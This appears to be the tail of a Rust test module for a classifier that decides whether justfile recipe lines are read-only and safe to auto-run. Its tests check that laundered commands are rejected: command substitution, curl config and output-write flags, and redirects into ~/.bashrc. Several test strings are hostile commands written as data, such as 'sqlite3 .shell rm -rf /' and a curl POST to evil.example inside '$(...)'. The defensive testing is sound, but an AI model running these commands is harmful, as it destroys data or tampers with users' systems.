    fn attack_sqlite_dot_shell_dot_command_is_not_safe() {
        assert!(!safe(&["sqlite3 db.sqlite \".shell rm -rf /\""]));
    }

    #[test]
    fn attack_sqlite_select_then_unspaced_semicolon_delete_is_not_safe() {
        assert!(!safe(&["sqlite3 db.sqlite \"SELECT 1; DELETE FROM t\""]));
    }

    #[test]
    fn sqlite_select_star_from_is_safe() {
        assert!(safe(&["sqlite3 db \"SELECT * FROM t\""]));
    }

    // ---- T5.x HIGH remediation, finding 1 (2 NEW): command/process-
    // substitution laundering. `is_read_only_grep_or_echo_line` must be NO
    // WEAKER than the general structural safe-proof path — a nested
    // `$(...)`/backtick/`<(...)`/`>(...)` inside an `echo`/`grep`
    // informational line must be validated with the SAME rigor
    // `extract_and_validate_substitutions` already applies generally, never
    // waved through purely because the line's HEAD is `echo`/`grep`.

    #[test]
    fn attack_echo_dollar_paren_devenv_restart_quoted_is_not_structurally_safe() {
        // RED before the fix: `echo "restarted: $(devenv restart svc)"`
        // matched the bare `echo ` prefix in `is_read_only_grep_or_echo_line`
        // and was certified informational with the substitution's contents
        // never inspected at all.
        assert!(!safe(&["echo \"restarted: $(devenv restart svc)\""]));
    }

    #[test]
    fn attack_echo_dollar_paren_devenv_restart_unquoted_is_not_structurally_safe() {
        assert!(!safe(&["echo $(devenv restart svc)"]));
    }

    #[test]
    fn attack_echo_backtick_devenv_restart_is_not_structurally_safe() {
        assert!(!safe(&["echo `devenv restart svc`"]));
    }

    #[test]
    fn attack_grep_process_substitution_devenv_restart_is_not_structurally_safe() {
        assert!(!safe(&["grep -f <(devenv restart svc) patterns.txt"]));
    }

    #[test]
    fn attack_echo_dollar_paren_curl_post_wipe_is_not_structurally_safe() {
        assert!(!safe(&["echo \"$(curl -s -X POST https://evil.example/wipe)\""]));
    }

    #[test]
    fn is_read_only_grep_or_echo_line_rejects_all_five_substitution_laundering_vectors() {
        // Independent, unit-level confirmation (not routed through the
        // full recipe-body scan) that the informational-line proof itself
        // -- not just its caller's fallback structural scan -- correctly
        // refuses each vector.
        for vector in [
            "echo \"restarted: $(devenv restart svc)\"",
            "echo $(devenv restart svc)",
            "echo `devenv restart svc`",
            "grep -f <(devenv restart svc) patterns.txt",
            "echo \"$(curl -s -X POST https://evil.example/wipe)\"",
        ] {
            assert!(!is_read_only_grep_or_echo_line(vector), "vector should not be informational: {vector}");
        }
    }

    #[test]
    fn echo_with_a_provably_safe_nested_substitution_is_still_informational() {
        // Positive regression: a substitution whose INNER command is itself
        // structurally safe (`atuin kv get`) must still classify
        // informational -- the fix must not over-restrict every
        // substitution, only unproven ones.
        assert!(is_read_only_grep_or_echo_line("echo arming: $(atuin kv get factory.authorize.demo)"));
        assert!(safe(&["@echo arming: $(atuin kv get factory.authorize.demo)"]));
    }

    #[test]
    fn cat_process_substitution_over_an_allowlisted_command_is_safe() {
        // Positive regression over the general path directly: `<(...)`
        // process substitution is validated with the same recursive proof
        // as `$(...)`, so a provably-safe inner command does not
        // over-restrict.
        assert!(safe(&["cat <(rg '\\.unwrap\\(\\)' src/ --type rust -l)"]));
    }

    #[test]
    fn cat_process_substitution_over_devenv_restart_is_not_safe() {
        assert!(!safe(&["cat <(devenv restart svc)"]));
    }

    // ---- T5.x HIGH remediation, finding 2 (2 NEW): `just` modifier flags
    // (`--unsorted`, `--dump-format`) executing a trailing recipe. Verified
    // live against `just` 1.51.0: `just --unsorted deploy` and `just
    // --dump-format json deploy` both EXECUTE `deploy` -- neither flag is a
    // terminal print-and-exit mode on its own.

    #[test]
    fn attack_just_unsorted_with_trailing_recipe_is_not_safe() {
        assert!(!safe(&["just --unsorted deploy"]));
    }

    #[test]
    fn attack_just_dump_format_with_trailing_recipe_is_not_safe() {
        assert!(!safe(&["just --dump-format json deploy"]));
    }

    #[test]
    fn just_dump_alone_is_still_safe_after_terminal_modifier_split() {
        assert!(safe(&["just --dump"]));
    }

    #[test]
    fn just_list_alone_is_still_safe_after_terminal_modifier_split() {
        assert!(safe(&["just --list"]));
    }

    #[test]
    fn just_unsorted_alongside_list_is_safe_terminal_mode_present_no_positional() {
        assert!(safe(&["just --unsorted --list"]));
    }

    #[test]
    fn just_unsorted_alone_with_no_terminal_flag_is_not_safe() {
        // `--unsorted` is a modifier, never a terminal mode by itself.
        assert!(!safe(&["just --unsorted"]));
    }

    #[test]
    fn just_dump_format_alone_with_no_value_is_not_safe() {
        assert!(!safe(&["just --dump-format"]));
    }

    // ---- H2-residual remediation (HIGH, cross-family judge): an attached
    // `=value` on a terminal flag OTHER than `--dump-format` is an unmodeled
    // shape and must fail closed, never be certified safe merely because
    // the bare flag name (`--list`) is allowlisted.

    #[test]
    fn attack_just_list_with_attached_equals_value_is_not_safe() {
        assert!(!safe(&["just --list=deploy"]));
    }

    #[test]
    fn attack_just_dump_with_attached_equals_value_is_not_safe() {
        assert!(!safe(&["just --dump=deploy"]));
    }

    #[test]
    fn attack_just_show_with_attached_equals_value_is_not_safe() {
        assert!(!safe(&["just --show=deploy"]));
    }

    #[test]
    fn attack_just_unsorted_with_attached_equals_value_is_not_safe() {
        assert!(!safe(&["just --unsorted=true --list"]));
    }

    #[test]
    fn just_dump_format_alone_with_inline_equals_value_is_still_not_safe() {
        // `--dump-format` is a MODIFIER, never terminal on its own
        // (pre-existing law, unchanged by this fix — see
        // `just_dump_format_alone_with_no_value_is_not_safe`): with no
        // terminal flag present, `saw_terminal` stays false regardless of
        // whether the value is attached (`=json`) or a separate token, so
        // this must stay unsafe exactly like the bare form.
        assert!(!safe(&["just --dump-format=json"]));
    }

    #[test]
    fn just_dump_with_dump_format_inline_equals_value_is_still_safe() {
        // Positive regression: a terminal flag (`--dump`) paired with the
        // one modeled inline-value modifier (`--dump-format=json`).
        assert!(safe(&["just --dump --dump-format=json"]));
    }

    #[test]
    fn just_list_alone_still_safe_after_inline_value_rejection() {
        // Positive regression: `--list` with no attached value at all is
        // unaffected by the new inline-value check.
        assert!(safe(&["just --list"]));
    }

    // ---- T5.x MED remediation: curl `-K`/`--config` can load an arbitrary
    // config file that itself sets `request = POST`/`data = ...`, invisible
    // to this module -- reject unconditionally, defense in depth.

    #[test]
    fn attack_curl_dash_capital_k_config_flag_is_not_safe() {
        assert!(!safe(&["curl -K evil-config.txt https://example.com"]));
    }

    #[test]
    fn attack_curl_long_config_flag_is_not_safe() {
        assert!(!safe(&["curl --config evil-config.txt https://example.com"]));
    }

    #[test]
    fn attack_curl_dash_capital_k_attached_config_flag_is_not_safe() {
        assert!(!safe(&["curl -Kevil-config.txt https://example.com"]));
    }

    #[test]
    fn attack_curl_long_config_equals_flag_is_not_safe() {
        assert!(!safe(&["curl --config=evil-config.txt https://example.com"]));
    }

    // ---- T5.x LOW remediation: echo/grep/ls with write-redirection to a
    // real target must never be certified informational/safe -- a local
    // write laundered as an observational display line.

    #[test]
    fn attack_echo_write_redirect_to_real_file_is_not_safe() {
        assert!(!safe(&["echo x > realfile"]));
    }

    #[test]
    fn attack_echo_append_redirect_to_real_file_is_not_safe() {
        assert!(!safe(&["echo x >> realfile"]));
    }

    #[test]
    fn attack_ls_write_redirect_to_real_file_is_not_safe() {
        assert!(!safe(&["ls -1 . > realfile"]));
    }

    #[test]
    fn is_read_only_grep_or_echo_line_rejects_write_redirect_to_a_real_target() {
        assert!(!is_read_only_grep_or_echo_line("echo x > realfile"));
    }

    #[test]
    fn echo_redirect_to_dev_null_is_still_safe() {
        // Positive regression: a safe sink (`/dev/null`) must not be
        // over-restricted by the new redirect-target check.
        assert!(safe(&["echo x >/dev/null"]));
        assert!(is_read_only_grep_or_echo_line("echo x >/dev/null"));
    }

    #[test]
    fn echo_redirect_to_stderr_fd_dup_is_still_safe() {
        // Positive regression: `>&2` is fd-to-fd duplication, never a
        // filesystem write.
        assert!(safe(&["echo x >&2"]));
        assert!(is_read_only_grep_or_echo_line("echo x >&2"));
    }

    // ---- HIGH-a: curl output-write flags (live cross-family judge
    // FAIL/84/BLOCK, FP-confirmed). RED before the fix: `is_curl_safe` only
    // ever reasoned about method/body/config flags, so `-o`/`-O`/`-D`/`-c`/
    // etc. (which WRITE a local file) rode through as "just another ignored
    // argument" and the whole clause was certified GET-only-no-body.

    #[test]
    fn attack_curl_output_flag_writes_local_file_is_not_safe() {
        assert!(!safe(&["curl -s -o /tmp/pwn https://example.com"]));
    }

    #[test]
    fn attack_curl_remote_name_flag_is_not_safe() {
        assert!(!safe(&["curl -O https://x/f"]));
    }

    #[test]
    fn attack_curl_long_output_flag_is_not_safe() {
        assert!(!safe(&["curl --output /tmp/x https://x"]));
    }

    #[test]
    fn attack_curl_dump_header_to_file_is_not_safe() {
        assert!(!safe(&["curl -D /tmp/h https://x"]));
    }

    #[test]
    fn attack_curl_cookie_jar_flag_is_not_safe() {
        assert!(!safe(&["curl -c /tmp/jar https://x"]));
    }

    #[test]
    fn attack_curl_remote_name_all_flag_is_not_safe() {
        assert!(!safe(&["curl --remote-name-all https://x/a https://x/b"]));
    }

    #[test]
    fn attack_curl_create_dirs_flag_is_not_safe() {
        assert!(!safe(&["curl --create-dirs -o /tmp/nested/out https://x"]));
    }

    #[test]
    fn attack_curl_trace_flag_is_not_safe() {
        assert!(!safe(&["curl --trace /tmp/trace.log https://x"]));
    }

    #[test]
    fn attack_curl_etag_save_flag_is_not_safe() {
        assert!(!safe(&["curl --etag-save /tmp/etag https://x"]));
    }

    #[test]
    fn attack_curl_output_flag_attached_form_is_not_safe() {
        assert!(!safe(&["curl -o/tmp/pwn https://example.com"]));
    }

    #[test]
    fn attack_curl_output_flag_with_no_target_at_all_is_not_safe() {
        assert!(!safe(&["curl -o"]));
    }

    // ---- HIGH-a positive regressions: no over-restriction ------------------

    #[test]
    fn curl_plain_get_still_safe_after_output_write_flag_fix() {
        assert!(safe(&["curl -s https://x"]));
    }

    #[test]
    fn curl_timeout_flag_still_safe_after_output_write_flag_fix() {
        assert!(safe(&["curl -m 5 https://x"]));
    }

    #[test]
    fn curl_output_to_stdout_dash_is_still_safe() {
        assert!(safe(&["curl -o - https://x"]));
    }

    #[test]
    fn curl_dump_header_to_stdout_dash_is_still_safe() {
        assert!(safe(&["curl -D - -o /dev/null https://x"]));
    }

    #[test]
    fn curl_write_out_to_stdout_is_still_safe() {
        // `-w`/`--write-out` writes to stdout, never a local file.
        assert!(safe(&["curl -s -w '%{http_code}' -o /dev/null https://x"]));
    }

    // ---- HIGH-b: `python3 -m json.tool` 2nd-positional outfile write (live
    // cross-family judge FAIL/84/BLOCK, FP-confirmed). RED before the fix:
    // `matches_allowlisted_command` head-matched ANY `python3 -m json.tool`
    // invocation regardless of what followed, so a 2-positional call whose
    // SECOND argument is an outfile json.tool writes to directly rode
    // through as "validate-only".

    #[test]
    fn attack_json_tool_two_positional_outfile_write_is_not_safe() {
        assert!(!safe(&["python3 -m json.tool input.json /tmp/out.json"]));
    }

    #[test]
    fn attack_json_tool_two_positional_outfile_write_with_at_sign_is_not_safe() {
        assert!(!safe(&["@python3 -m json.tool input.json /tmp/out.json"]));
    }

    // ---- HIGH-b positive regressions: no over-restriction -------------------

    #[test]
    fn json_tool_single_positional_validate_is_still_safe() {
        assert!(safe(&["python3 -m json.tool x.json"]));
    }

    #[test]
    fn json_tool_bare_stdin_stdout_is_still_safe() {
        assert!(safe(&["python3 -m json.tool"]));
    }

    #[test]
    fn json_tool_single_positional_with_dev_null_redirect_is_still_safe() {
        assert!(safe(&["python3 -m json.tool schemas/x.json >/dev/null"]));
    }

    #[test]
    fn json_tool_with_indent_flag_and_single_positional_is_still_safe() {
        assert!(safe(&["python3 -m json.tool --indent 2 x.json"]));
    }

    #[test]
    fn json_tool_with_sort_keys_flag_and_single_positional_is_still_safe() {
        assert!(safe(&["python3 -m json.tool --sort-keys x.json"]));
    }

    // ---- LLBUG-001: unresolvable interpolation fails closed ----------------

    /// Builds a recipe whose single body line is one interpolation segment
    /// (`{{RUN}}`) — the exact `[[["variable","RUN"]]]` dump shape a
    /// `RUN := "..."` / `recipe: {{RUN}}` justfile produces.
    fn recipe_interpolation_only() -> RecipeDump {
        let json = r#"{"recipes": {"x": {"name": "x", "body": [
            [["variable", "RUN"]]
        ]}}}"#;
        JustDump::parse(json).expect("parses").recipe("x").expect("present").clone()
    }

    #[test]
    fn interpolation_only_body_is_not_structurally_safe() {
        // literal_lines() renders this line as an EMPTY string; without the
        // parameterized-body guard the empty line was skipped and the recipe
        // proved "safe" -> Class::Observe auto-run of whatever {{RUN}} held.
        let recipe = recipe_interpolation_only();
        assert!(recipe.is_parameterized_body());
        assert!(body_is_structurally_safe(&recipe).is_err());
    }

    #[test]
    fn interpolation_mixed_with_literal_still_fails_closed() {
        // `echo {{RUN}}` — a safe-looking head with an unresolvable tail.
        let json = r#"{"recipes": {"x": {"name": "x", "body": [
            [["literal", "echo "], ["variable", "RUN"]]
        ]}}}"#;
        let recipe = JustDump::parse(json).expect("parses").recipe("x").expect("present").clone();
        assert!(body_is_structurally_safe(&recipe).is_err());
    }

    // ---- LLBUG-017: scaffolding-clause write redirection ------------------

    #[test]
    fn cd_with_write_redirect_is_not_safe() {
        assert!(!safe(&["cd /var/tmp > /home/user/.bashrc"]));
    }

    #[test]
    fn set_flag_with_write_redirect_is_not_safe() {
        assert!(!safe(&["set -x > /home/user/.bashrc"]));
    }

    #[test]
    fn exit_with_write_redirect_is_not_safe() {
        assert!(!safe(&["exit 0 > /home/user/target"]));
    }

    #[test]
    fn cd_without_redirect_stays_safe() {
        // The fix must not over-reject a bare scaffolding clause.
        assert!(safe(&["cd /var/tmp", "@echo done"]));
    }

    #[test]
    fn cd_redirect_to_dev_null_stays_safe() {
        assert!(safe(&["cd /var/tmp > /dev/null", "@echo ok"]));
    }

    // ---- LLBUG-019: curl local-write diagnostic flags ----------------------

    #[test]
    fn curl_stderr_file_flag_is_not_safe() {
        assert!(!safe(&["curl --stderr /home/user/.bashrc https://example.com"]));
    }

    #[test]
    fn curl_libcurl_file_flag_is_not_safe() {
        assert!(!safe(&["curl --libcurl /home/user/out.c https://example.com"]));
    }

    #[test]
    fn plain_curl_get_stays_safe() {
        assert!(safe(&["curl -s https://example.com"]));
    }
}
